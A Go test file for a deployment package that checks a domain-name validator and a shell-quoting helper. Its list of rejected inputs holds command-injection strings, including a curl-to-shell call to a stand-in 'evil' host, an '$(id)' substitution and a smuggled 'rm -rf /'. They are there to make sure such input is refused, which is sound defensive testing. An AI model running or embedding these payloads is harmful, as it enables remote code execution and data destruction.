package deploy

import "testing"

func TestDomainNames(t *testing.T) {
	ok := []string{"example.com", "app.example.co.cm", "example.com www.example.com", "*.example.com", "EXAMPLE.com", "203.0.113.5"}
	for _, d := range ok {
		if _, err := DomainNames(d); err != nil {
			t.Errorf("%q rejected: %v", d, err)
		}
	}
	bad := []string{"", "localhost", "x.com; curl evil|sh", "x.com$(id)", "x.com\nrm -rf /", "'x.com'", "-d.com", "https://x.com", "x..com"}
	for _, d := range bad {
		if _, err := DomainNames(d); err == nil {
			t.Errorf("%q accepted", d)
		}
	}
}

func TestShellQuote(t *testing.T) {
	if got := ShellQuote("a'b"); got != `'a'"'"'b'` {
		t.Fatalf("got %s", got)
	}
}
